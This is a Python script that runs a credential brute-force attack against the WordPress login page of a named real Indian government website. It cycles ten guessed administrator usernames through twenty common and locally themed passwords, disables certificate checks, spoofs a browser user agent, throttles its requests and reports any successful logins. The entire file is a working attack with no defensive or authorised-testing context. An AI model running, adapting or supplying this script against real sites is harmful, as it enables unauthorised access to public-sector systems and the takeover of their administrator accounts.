import requests, re, time, itertools
from concurrent.futures import ThreadPoolExecutor, as_completed
requests.packages.urllib3.disable_warnings()
base="https://www.pmrda.gov.in"
users=["admin","editor","pmrdaadmin","webmaster","info","contact","pr","media","pmrda","administrator"]
pwds=["admin","admin123","Admin@123","Password@123","welcome","Welcome1","pmrda123","PMRDA@123",
      "Pune@123","pune123","india123","India@123","changeme","letmein","qwerty","admin@123",
      "wordpress","WordPress1","test123","P@ssw0rd"]
def t(u,p):
    s=requests.Session(); s.verify=False
    s.headers.update({"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0"})
    s.cookies.set("wordpress_test_cookie","WP Cookie check")
    try:
        r=s.get(base+"/wp-login.php",timeout=15)
        r2=s.post(base+"/wp-login.php",data={"log":u,"pwd":p,"wp_lang":"","redirect_to":base+"/wp-admin/","rememberme":"forever","testcookie":"1"},timeout=20,allow_redirects=True)
        if r2.status_code==200 and "/wp-admin" in r2.url:
            return ("HIT",u,p,r2.url)
        err=re.search(r'<div id="login_error">([^<]+)',r2.text)
        if err and "error" in r2.url: return None
        if "/wp-admin" in r2.url: return ("HIT",u,p,r2.url)
        return None
    except Exception as e:
        return ("ERR",u,p,str(e)[:60])
hits=[]
with ThreadPoolExecutor(max_workers=2) as ex:
    futs=[ex.submit(t,u,p) for u,p in itertools.product(users,pwds)]
    for f in as_completed(futs):
        res=f.result()
        if res and res[0]=="HIT":
            hits.append(res); print("HIT:",res)
        time.sleep(0.8)
print("done, hits:",len(hits))
